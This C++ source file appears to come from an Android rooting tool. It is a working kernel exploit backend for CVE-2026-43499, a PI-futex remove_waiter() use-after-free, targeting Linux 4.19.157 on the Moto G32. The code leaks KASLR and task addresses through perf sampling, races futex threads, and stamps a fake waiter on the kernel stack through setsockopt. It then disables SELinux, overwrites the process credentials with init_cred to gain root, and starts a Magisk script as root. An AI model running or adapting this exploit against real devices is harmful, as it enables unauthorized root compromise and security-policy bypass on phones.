/*
 * SPDX-License-Identifier: GPL-2.0-only
 *
 * Linux 4.19.157-perf+ legacy backend for Motorola Moto G32 (devon).
 *
 * Derived from the 4.19 GhostLock adaptation by mouyase
 * (ghostlock-cve-2026-43499-4.19-alioth, GPL-2.0-only), which derives from
 * Repobor/ghostlock-cve-2026-43499-4.19-thyme (GPL-2.0) and
 * ccp-p/ghostlock-cve-2026-43499-4.19-k40 (Apache-2.0). See NOTICE.
 *
 * Uses the same CVE-2026-43499 remove_waiter() UAF as the main backend, but
 * the 4.19 PI-futex race is structurally different: five worker threads,
 * MCAST_BLOCK_SOURCE stack stamping, perf-based KASLR/current leaks and
 * runtime image virtual addresses. Offsets come from the validated profile;
 * only the exact release's syscall-entry / __schedule anchors are constants.
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include "session/backend/cve_2026_43499_legacy419.hpp"

#include "attack/ops.hpp"
#include "session/exploit_session.hpp"
#include "support/logging.h"

#include <fcntl.h>
#include <linux/futex.h>
#include <linux/perf_event.h>

/* Host data-flow builds shadow <linux/futex.h> with a constants-free stub. */
#ifndef FUTEX_WAIT_REQUEUE_PI
#define FUTEX_WAIT_REQUEUE_PI 11
#define FUTEX_CMP_REQUEUE_PI 12
#define FUTEX_LOCK_PI 6
#define FUTEX_UNLOCK_PI 7
#define FUTEX_PRIVATE_FLAG 128
#endif
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include <array>
#include <pthread.h>
#include <cerrno>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

namespace lsprivilege::session::backend {
    namespace {
        constexpr const char *kRelease = "4.19.157-perf+";
        /* Exact-release anchors from the T2SNS33.73-22-3-19 Image. */
        constexpr uint64_t kHot[] = {
            0x1cf18ULL, 0x1cf24ULL, 0x1cf30ULL, 0x1cf60ULL, 0x1cf64ULL,
            0x1cf74ULL, 0x1cf88ULL, 0x1ce98ULL, 0x1cec4ULL, 0x4b00ULL, 0x4b04ULL,
        };
        constexpr uint64_t kScheduleOff = 0x11a61f0ULL;
        constexpr uint64_t kScheduleLen = 0xdc8ULL;
        constexpr uint64_t kInitStackOff = 0x1da0000ULL;
        constexpr int kT2TimeoutMs = 3000;
        constexpr int kCleanupTimeoutMs = 200;

        struct Prec {
            uint64_t ip, sp, x8, x19, x20, x25;
        };

        struct Legacy419 {
            uint64_t text = 0, cur = 0;
            uint64_t init_task = 0, init_cred = 0, selinux_state = 0;
            uint32_t task_cred = 0;
            int cpu_w = -1, cpu_h = -1;
            int sock = -1;
            int fs[8][6]{}; /* L, L2, M1, M2, Bf, K */
            int nfs = 0;
            /* stage state */
            uint64_t stack_base = 0, fake_lock = 0;
            uint64_t pc = 0, right = 0, lock = 0, task = 0;
            volatile int h_locked = 0, h_unlock = 0;
            volatile int t1_go = 0, t1_owns_l = 0, t1_blocked_m1 = 0, t1_done = 0, t1_ret = 0;
            volatile int t2_go = 0, t2_owns_m1 = 0, t2_done = 0, t2_ret = 0;
            volatile int w_owns_bf = 0, w_owns_m2 = 0, w_queued = 0, w_returned = 0, w_ret = 0;
            volatile int stamp_go = 0, w_stamped = 0, stamp_ret = 0;
            volatile int hb_go = 0, hb_started = 0, hb_ret = 0, hb_done = 0;
            volatile int tid_w = 0, tid_hb = 0, tid_t1 = 0, tid_t2 = 0;
            volatile int cl_req[8]{}, cl_done[8]{}, cl_ret[8]{};
        };

        void ms(int n) {
            struct timespec ts = {.tv_sec = n / 1000, .tv_nsec = (long) (n % 1000) * 1000000L};
            nanosleep(&ts, nullptr);
        }

        int fut(int *u, int op, int val, void *to, int *u2, int v3) {
            errno = 0;
            const long r = syscall(SYS_futex, u, op | FUTEX_PRIVATE_FLAG, val, to, u2, v3);
            return (r < 0) ? -errno : static_cast<int>(r);
        }

        int lock_pi(int *u) { return fut(u, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0); }
        int lock_pi_to(int *u, int ms_to) {
            /* FUTEX_LOCK_PI takes an absolute CLOCK_REALTIME deadline. */
            struct timespec ts{};
            clock_gettime(CLOCK_REALTIME, &ts);
            ts.tv_sec += ms_to / 1000;
            ts.tv_nsec += (long) (ms_to % 1000) * 1000000L;
            if (ts.tv_nsec >= 1000000000L) { ts.tv_sec++; ts.tv_nsec -= 1000000000L; }
            return fut(u, FUTEX_LOCK_PI, 0, &ts, nullptr, 0);
        }
        int unlock_pi(int *u) { return fut(u, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0); }
        int cmp_requeue_pi(int *u, int *u2) {
            return fut(u, FUTEX_CMP_REQUEUE_PI, 1, (void *) (uintptr_t) 1, u2, 0);
        }

        int perf_open(int period) {
            struct perf_event_attr pe{};
            pe.type = PERF_TYPE_SOFTWARE;
            pe.size = sizeof(pe);
            pe.config = PERF_COUNT_SW_CPU_CLOCK;
            pe.sample_period = static_cast<decltype(pe.sample_period)>(period);
            pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
            pe.sample_regs_intr = (1ULL << 33) - 1;
            pe.wakeup_events = 64;
            pe.exclude_user = 1;
            pe.exclude_hv = 1;
            pe.disabled = 1;
            return static_cast<int>(syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0));
        }

        int collect(Prec *out, int max, int period, int mode, long it, long sleep_ns = 1000L) {
            int fd = perf_open(period);
            const size_t data_sz = 4 * 1024 * 1024;
            if (fd < 0) {
                pr_warning("legacy419: perf_event_open failed errno=%d\n", errno);
                return 0;
            }
            void *base = mmap(nullptr, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
            if (base == MAP_FAILED) {
                pr_warning("legacy419: perf mmap failed errno=%d\n", errno);
                close(fd);
                return 0;
            }
            ioctl(fd, PERF_EVENT_IOC_RESET, 0);
            ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
            if (mode == 0) {
                for (long i = 0; i < it; i++) syscall(SYS_getppid);
            } else if (mode == 2) {
                struct timespec ts = {.tv_sec = 0, .tv_nsec = sleep_ns};
                for (long i = 0; i < it; i++) syscall(SYS_nanosleep, &ts, nullptr);
            }
            ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
            int n = 0;
            auto *meta = static_cast<struct perf_event_mmap_page *>(base);
            auto *data = static_cast<unsigned char *>(base) + 4096;
            __sync_synchronize();
            uint64_t head = meta->data_head, tail = meta->data_tail;
            while (tail < head && n < max) {
                struct perf_event_header hdr;
                size_t off = tail % data_sz;
                memcpy(&hdr, data + off, sizeof(hdr));
                if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
                if (hdr.type == PERF_RECORD_SAMPLE) {
                    unsigned char *p = data + off + sizeof(hdr);
                    uint64_t regs[33];
                    memcpy(&out[n].ip, p, 8);
                    p += 16;
                    memcpy(regs, p, sizeof(regs));
                    out[n].sp = regs[31];
                    out[n].x19 = regs[19];
                    out[n].x20 = regs[20];
                    out[n].x25 = regs[25];
                    n++;
                }
                tail += hdr.size;
            }
            meta->data_tail = tail;
            munmap(base, data_sz + 4096);
            close(fd);
            return n;
        }

        bool is_task_ptr(uint64_t v) {
            return (v >> 40) == 0xffffffULL && (v & 7) == 0;
        }

        bool leak_slide(Legacy419 &s) {
            constexpr size_t N = 60000;
            std::vector<Prec> rs(N);
            uint64_t cand[256]{};
            int cnt[256]{};
            int nc = 0, best = 0;
            uint64_t bs = 0;
            const int n = collect(rs.data(), static_cast<int>(N), 60, 0, 400000L);
            if (n < 50) {
                pr_warning("legacy419: kaslr leak failed n=%d\n", n);
                return false;
            }
            for (size_t i = 0; i < static_cast<size_t>(n); i++) {
                for (uint64_t h : kHot) {
                    uint64_t c = (rs[i].ip - 0xffffff8008080000ULL - h) & ~0x1fffffULL;
                    int k;
                    for (k = 0; k < nc; k++) if (cand[k] == c) break;
                    if (k == nc) { if (nc >= 256) continue; cand[nc] = c; cnt[nc] = 0; nc++; }
                    cnt[k]++;
                    if (cnt[k] > best) { best = cnt[k]; bs = c; }
                }
            }
            if (best < 8) {
                pr_warning("legacy419: kaslr slide undetermined best=%d n=%d\n", best, n);
                return false;
            }
            s.text = 0xffffff8008080000ULL + bs;
            pr_success("legacy419: kaslr text=%016llx votes=%d\n",
                       (unsigned long long) s.text, best);
            return true;
        }

        bool leak_current(Legacy419 &s) {
            constexpr size_t N = 150000;
            std::vector<Prec> rs(N);
            const uint64_t lo = s.text + kScheduleOff, hi = lo + kScheduleLen;
            /* 1 us nanosleeps can expire before schedule_hrtimeout_range_clock
             * reaches schedule() (t.task becomes NULL), leaving no samples in
             * __schedule under load. Retry with a longer sleep that is
             * guaranteed to block in __schedule. */
            static const long kSleepNs[] = {1000L, 50000L, 50000L};
            for (int attempt = 0; attempt < 3; attempt++) {
                const long sleep_ns = kSleepNs[attempt];
                const long it = sleep_ns >= 50000L ? 10000L : 30000L;
                uint64_t vals[64]{};
                int cnt[64]{};
                int nv = 0, best = 0, in_func = 0;
                uint64_t bv = 0;
                const int n = collect(rs.data(), static_cast<int>(N), 60, 2, it, sleep_ns);
                for (size_t i = 0; i < static_cast<size_t>(n); i++) {
                    if (rs[i].ip < lo || rs[i].ip >= hi) continue;
                    in_func++;
                    uint64_t v = rs[i].x25;
                    if (!is_task_ptr(v)) continue;
                    int k;
                    for (k = 0; k < nv; k++) if (vals[k] == v) break;
                    if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
                    cnt[k]++;
                    if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
                }
                if (bv && best >= 3) {
                    s.cur = bv;
                    pr_success("legacy419: current=%016llx hits=%d/%d attempt=%d\n",
                               (unsigned long long) bv, best, in_func, attempt + 1);
                    return true;
                }
                pr_warning("legacy419: current leak attempt=%d failed n=%d in_func=%d best=%d\n",
                           attempt + 1, n, in_func, best);
                ms(100);
            }
            return false;
        }

        void leak_own_stack(Legacy419 &s) {
            constexpr size_t N = 8192;
            std::vector<Prec> rs(N);
            uint64_t blocks[64]{};
            int bcnt[64]{};
            int nb = 0, best = 0, ok = 0;
            uint64_t maj = 0;
            const int n = collect(rs.data(), static_cast<int>(N), 60, 0, 400000L);
            for (size_t i = 0; i < static_cast<size_t>(n); i++) {
                uint64_t sp = rs[i].sp;
                if ((sp >> 40) != 0xffffffULL) continue;
                ok++;
                uint64_t b = sp & ~0x3fffULL;
                int k;
                for (k = 0; k < nb; k++) if (blocks[k] == b) break;
                if (k == nb) { if (nb >= 64) continue; blocks[nb] = b; bcnt[nb] = 0; nb++; }
                if (++bcnt[k] > best) { best = bcnt[k]; maj = b; }
            }
            s.stack_base = maj;
            pr_info("legacy419: stack leak n=%d ok=%d votes=%d base=%016llx\n",
                    n, ok, best, (unsigned long long) maj);
        }

        void *h_thr(void *arg) {
            auto *s = static_cast<Legacy419 *>(arg);
            lock_pi(&s->fs[s->nfs - 1][0]);
            s->h_locked = 1;
            while (!s->h_unlock) sched_yield();
            unlock_pi(&s->fs[s->nfs - 1][0]);
            return nullptr;
        }
        void *t1_thr(void *arg) {
            auto *s = static_cast<Legacy419 *>(arg);
            int *f = s->fs[s->nfs - 1];
            s->tid_t1 = (int) syscall(SYS_gettid);
            while (!s->t1_go) sched_yield();
            lock_pi(&f[0]);
            s->t1_owns_l = 1;
            __sync_synchronize();
            ms(20);
            s->t1_blocked_m1 = 1;
            __sync_synchronize();
            s->t1_ret = lock_pi(&f[2]);
            s->t1_done = 1;
            return nullptr;
        }
        void *t2_thr(void *arg) {
            auto *s = static_cast<Legacy419 *>(arg);
            int *f = s->fs[s->nfs - 1];
            s->tid_t2 = (int) syscall(SYS_gettid);
            while (!s->t2_go) sched_yield();
            lock_pi(&f[2]);
            s->t2_owns_m1 = 1;
            __sync_synchronize();
            ms(20);
            s->t2_ret = lock_pi_to(&f[3], kT2TimeoutMs);
            s->t2_done = 1;
            return nullptr;
        }
        void *w_thr(void *arg) {
            auto *s = static_cast<Legacy419 *>(arg);
            const int idx = s->nfs - 1;
            int *f = s->fs[idx];
            s->tid_w = (int) syscall(SYS_gettid);
            if (s->cpu_w >= 0) {
                cpu_set_t set;
                CPU_ZERO(&set);
                CPU_SET(s->cpu_w, &set);
                (void) sched_setaffinity(0, sizeof(set), &set);
                (void) setpriority(PRIO_PROCESS, 0, -20);
            }
            leak_own_stack(*s);
            __sync_synchronize();
            lock_pi(&f[4]);
            s->w_owns_bf = 1;
            __sync_synchronize();
            lock_pi(&f[3]);
            s->w_owns_m2 = 1;
            __sync_synchronize();
            while (!s->w_queued) sched_yield();
            s->w_ret = fut(&f[1], FUTEX_WAIT_REQUEUE_PI, 0, nullptr, &f[0], 0);
            s->w_returned = 1;
            __sync_synchronize();
            while (!s->stamp_go) sched_yield();
            {
                unsigned char buf[0x108]{};
                uint16_t af = AF_INET;
                const uint64_t v_pc = s->pc, v_right = s->right;
                const uint64_t v_task = s->task, v_lock = s->lock;
                const uint32_t v_prio = 111;
                memcpy(buf + 8, &af, 2);
                memcpy(buf + 0x88, &af, 2);
                memcpy(buf + 0x78 + 0x00, &v_pc, 8);
                memcpy(buf + 0x78 + 0x08, &v_right, 8);
                const uint64_t zero = 0;
                /* W_LEFT (0x10) lands on the gsr_source family at 0x88; the
                 * copy_from_user has already happened, so the setsockopt
                 * returns an error after stamping, exactly like the proven
                 * payload. W_DLINE (0x48) is zeroed as well. */
                memcpy(buf + 0x78 + 0x10, &zero, 8);
                memcpy(buf + 0x78 + 0x30, &v_task, 8);
                memcpy(buf + 0x78 + 0x38, &v_lock, 8);
                memcpy(buf + 0x78 + 0x40, &v_prio, 4);
                memcpy(buf + 0x78 + 0x48, &zero, 8);
                errno = 0;
                const int sr = setsockopt(s->sock, IPPROTO_IP, 43, buf, sizeof(buf));
                s->stamp_ret = (sr < 0) ? -errno : sr;
            }
            /* Trigger H_B immediately: any reschedule on this thread's
             * kernel stack (do_notify_resume -> schedule) would overwrite the
             * stamped waiter at depth 0x328. */
            __sync_synchronize();
            s->hb_go = 1;
            __sync_synchronize();
            s->w_stamped = 1;
            __sync_synchronize();
            {
                int seen = 0;
                for (;;) {
                    if (s->cl_req[idx] != seen) {
                        seen = s->cl_req[idx];
                        s->cl_ret[idx] = lock_pi_to(&f[5], kCleanupTimeoutMs);
                        s->cl_done[idx] = seen;
                    }
                    /* No syscall here: sched_yield() would reuse this
                     * thread's kernel stack and overwrite the stamped waiter
                     * before the trigger consumes it. */
#if defined(__aarch64__)
                    __asm__ volatile("yield" ::: "memory");
#else
                    __asm__ volatile("" ::: "memory");
#endif
                }
            }
        }
        void *hb_thr(void *arg) {
            auto *s = static_cast<Legacy419 *>(arg);
            int *f = s->fs[s->nfs - 1];
            s->tid_hb = (int) syscall(SYS_gettid);
            if (s->cpu_h >= 0) {
                cpu_set_t set;
                CPU_ZERO(&set);
                CPU_SET(s->cpu_h, &set);
                (void) sched_setaffinity(0, sizeof(set), &set);
                (void) setpriority(PRIO_PROCESS, 0, -10);
            }
            while (!s->hb_go) sched_yield();
            s->hb_started = 1;
            __sync_synchronize();
            s->hb_ret = lock_pi(&f[4]);
            s->hb_done = 1;
            return nullptr;
        }

        void cleanup_stage(Legacy419 &s) {
            const int idx = s.nfs - 1;
            int *f = s.fs[idx];
            if (!s.w_returned) return;
            if (lock_pi(&f[5])) { pr_warning("legacy419: cleanup lock K failed\n"); return; }
            int req = s.cl_done[idx] + 1;
            __sync_synchronize();
            s.cl_req[idx] = req;
            __sync_synchronize();
            for (int i = 0; i < 3000 && s.cl_done[idx] != req; i++) ms(1);
            unlock_pi(&f[5]);
            pr_info("legacy419: cleanup req=%d done=%d ret=%d\n", req, s.cl_done[idx], s.cl_ret[idx]);
        }

        bool run_stage(Legacy419 &s, uint64_t pc, uint64_t right) {
            if (s.nfs >= 8) return false;
            s.nfs++;
            int *f = s.fs[s.nfs - 1];
            for (int i = 0; i < 6; i++) f[i] = 0;
            s.pc = pc; s.right = right;
            s.h_locked = 0; s.h_unlock = 0;
            s.t1_go = 0; s.t1_owns_l = 0; s.t1_blocked_m1 = 0; s.t1_done = 0; s.t1_ret = 0;
            s.t2_go = 0; s.t2_owns_m1 = 0; s.t2_done = 0; s.t2_ret = 0;
            s.w_owns_bf = 0; s.w_owns_m2 = 0; s.w_queued = 0; s.w_returned = 0; s.w_ret = 0;
            s.stamp_go = 0; s.w_stamped = 0; s.stamp_ret = 0;
            s.hb_go = 0; s.hb_started = 0; s.hb_ret = 0; s.hb_done = 0;
            s.stack_base = 0;
            const int idx = s.nfs - 1;
            s.cl_req[idx] = 0; s.cl_done[idx] = 0; s.cl_ret[idx] = 0;

            pthread_t thW, thH, thT1, thT2, thHB;
            pthread_create(&thW, nullptr, w_thr, &s);
            for (int i = 0; i < 3000 && !s.stack_base; i++) ms(1);
            if (!s.stack_base) { pr_warning("legacy419: stage W stack leak failed\n"); return false; }
            pr_info("legacy419: stage stack=%016llx\n", (unsigned long long) s.stack_base);
            s.fake_lock = s.stack_base + 0x100;
            s.lock = s.fake_lock;
            pthread_create(&thH, nullptr, h_thr, &s);
            pthread_create(&thT1, nullptr, t1_thr, &s);
            pthread_create(&thT2, nullptr, t2_thr, &s);
            pthread_create(&thHB, nullptr, hb_thr, &s);
            while (!s.h_locked || !s.w_owns_bf || !s.w_owns_m2) ms(1);
            s.t2_go = 1; __sync_synchronize();
            while (!s.t2_owns_m1) ms(1);
            ms(120);
            s.t1_go = 1; __sync_synchronize(); ms(150); s.h_unlock = 1; __sync_synchronize();
            for (int i = 0; i < 3000 && !s.t1_owns_l; i++) ms(1);
            ms(150);
            while (!s.t1_blocked_m1) ms(1);
            ms(250);
            s.w_queued = 1; __sync_synchronize(); ms(250);
            int r1 = cmp_requeue_pi(&f[1], &f[0]);
            pr_info("legacy419: requeue1=%d t2_done_at_requeue=%d\n", r1, s.t2_done);
            if (r1 != -EDEADLK) { cleanup_stage(s); return false; }
            /* Wait for T2 timeout while W is still blocked in the wait. */
            for (int i = 0; i < kT2TimeoutMs + 3000 && !s.t2_done; i++) ms(1);
            if (!s.t2_done) { pr_warning("legacy419: T2 timeout wait failed\n"); cleanup_stage(s); return false; }
            pr_info("legacy419: t2 done\n");
            f[0] = 0; __sync_synchronize();
            ms(50);
            (void) cmp_requeue_pi(&f[1], &f[0]);
            for (int i = 0; i < 3000 && !s.w_returned; i++) ms(1);
            if (!s.w_returned) { pr_warning("legacy419: W did not return\n"); cleanup_stage(s); return false; }
            pr_info("legacy419: w returned\n");
            s.stamp_go = 1; __sync_synchronize();
            for (int i = 0; i < 3000 && !s.w_stamped; i++) ms(1);
            if (!s.w_stamped) { pr_warning("legacy419: W did not stamp\n"); cleanup_stage(s); return false; }
            pr_info("legacy419: w stamped ret=%d pc=%016llx right=%016llx task=%016llx lock=%016llx\n",
                    s.stamp_ret, (unsigned long long) s.pc, (unsigned long long) s.right,
                    (unsigned long long) s.task, (unsigned long long) s.lock);
            for (int i = 0; i < 3000 && !s.hb_started; i++) ms(1);
            pr_info("legacy419: hb started=%d\n", s.hb_started);
            ms(300);
            pr_info("legacy419: post-trigger-300ms hb_done=%d\n", s.hb_done);
            ms(1200);
            pr_info("legacy419: hb done=%d ret=%d\n", s.hb_done, s.hb_ret);
            cleanup_stage(s);
            pr_info("legacy419: stage returned\n");
            return true;
        }
    } // namespace

    bool legacy419_profile_supported(const profile::kernel_offsets &decoded) noexcept {
        return decoded.uname_r && std::strcmp(decoded.uname_r, kRelease) == 0 &&
               decoded.meta.kernel_major == 4 &&
               decoded.route == profile::kRouteMulticastWaiter &&
               decoded.task.cred != 0 && decoded.offsets.init_cred != 0 &&
               decoded.offsets.selinux_enforcing != 0;
    }

    StageResult run_legacy_419(ExploitSession &session, const profile::kernel_offsets &decoded,
                               const char *, bool) {
        (void) session;
        /* run_setup() (which normally sets stdio unbuffered) is skipped for the
         * 4.19 dispatch; without this, a kernel panic loses the whole log. */
        setvbuf(stdout, nullptr, _IONBF, 0);
        setvbuf(stderr, nullptr, _IONBF, 0);
        signal(SIGPIPE, SIG_IGN);
        if (!legacy419_profile_supported(decoded)) {
            pr_warning("legacy419: unsupported profile (requires %s / kernel_major 4 / multicast_waiter)\n", kRelease);
            return StageResult::Failed;
        }
        Legacy419 s{};
        {
            cpu_set_t allowed;
            CPU_ZERO(&allowed);
            if (sched_getaffinity(0, sizeof(allowed), &allowed) == 0) {
                int cpus[CPU_SETSIZE];
                int n = 0;
                for (int i = 0; i < CPU_SETSIZE; i++) {
                    if (CPU_ISSET(i, &allowed)) cpus[n++] = i;
                }
                if (n >= 2) {
                    s.cpu_w = cpus[n - 1];
                    s.cpu_h = cpus[n - 2];
                } else if (n == 1) {
                    s.cpu_w = cpus[0];
                    s.cpu_h = cpus[0];
                }
            }
        }
        s.init_task = decoded.offsets.init_task;
        s.init_cred = decoded.offsets.init_cred;
        s.selinux_state = decoded.offsets.selinux_enforcing >= 1
                              ? decoded.offsets.selinux_enforcing - 1
                              : decoded.offsets.selinux_enforcing;
        s.task_cred = decoded.task.cred;
        s.sock = static_cast<int>(socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0));
        if (s.sock < 0) return StageResult::Failed;
        if (!leak_slide(s)) { close(s.sock); return StageResult::Failed; }
        if (!leak_current(s)) { close(s.sock); return StageResult::Failed; }
        s.task = s.text + s.init_task;
        pr_info("legacy419: cpus W=%d H_B=%d\n", s.cpu_w, s.cpu_h);
        pr_info("legacy419: text=%016llx current=%016llx init_task=%llx init_cred=%llx selinux=%llx task_cred=%x\n",
                (unsigned long long) s.text, (unsigned long long) s.cur,
                (unsigned long long) s.init_task, (unsigned long long) s.init_cred,
                (unsigned long long) s.selinux_state, s.task_cred);
        /* r1: selinux_state = &init_stack */
        bool ok = false;
        for (int attempt = 0; attempt < 3 && !ok; attempt++) {
            const bool staged = run_stage(s, s.text + kInitStackOff, s.text + s.selinux_state);
            const int e = attack::check_selinux_off();
            pr_info("legacy419: r1 attempt=%d staged=%d selinux_off=%d\n", attempt + 1, staged ? 1 : 0, e);
            if (staged && e) ok = true;
        }
        if (!ok) { pr_warning("legacy419: r1 failed\n"); close(s.sock); return StageResult::Failed; }
        pr_success("legacy419: r1-verified (SELinux permissive)\n");
        /* r2: current->cred = &init_cred */
        ok = false;
        for (int attempt = 0; attempt < 3 && !ok; attempt++) {
            if (!run_stage(s, s.text + s.init_cred, s.cur + s.task_cred)) break;
            if (geteuid() == 0) ok = true;
        }
        if (!ok) { pr_warning("legacy419: r2 failed\n"); close(s.sock); return StageResult::Failed; }
        pr_success("legacy419: r2-verified (euid=0)\n");
        close(s.sock);
        /* Userspace Magisk handoff: CONFIG_MODULE_SIG_FORCE=y blocks unsigned
         * .ko late-load, so the temporary root manager is started by the
         * device's Magisk setup helper if it has been staged. */
        const char *magisk_setup = "/data/local/tmp/setup_magisk_devon.sh";
        const char *magisk_bin = "/data/local/tmp/.magisk-w/magisk";
        if (access(magisk_setup, R_OK) == 0 && access(magisk_bin, X_OK) == 0) {
            pr_warning("legacy419: in Magisk app do NOT use Install/Direct Install/Patch boot or Magisk update; only normal app updates are safe (boot image writes break OS verification)\n");
            const pid_t pid = fork();
            if (pid == 0) {
                setsid();
                (void) setresgid(0, 0, 0);
                (void) setresuid(0, 0, 0);
                const int devnull = open("/dev/null", O_RDWR);
                if (devnull >= 0) {
                    (void) dup2(devnull, 0);
                    (void) dup2(devnull, 1);
                    (void) dup2(devnull, 2);
                    if (devnull > 2) close(devnull);
                }
                execl("/system/bin/sh", "sh", magisk_setup, static_cast<char *>(nullptr));
                _exit(127);
            }
            if (pid > 0) {
                pr_success("legacy419: Magisk userspace handoff started pid=%d\n", static_cast<int>(pid));
            } else {
                pr_warning("legacy419: Magisk handoff fork failed errno=%d\n", errno);
            }
        } else if (access(magisk_setup, R_OK) != 0) {
            pr_warning("legacy419: %s not staged; temporary root only\n", magisk_setup);
        } else {
            pr_warning("legacy419: Magisk binary missing at %s; temporary root only\n", magisk_bin);
        }
        return StageResult::Done;
    }
} // namespace lsprivilege::session::backend
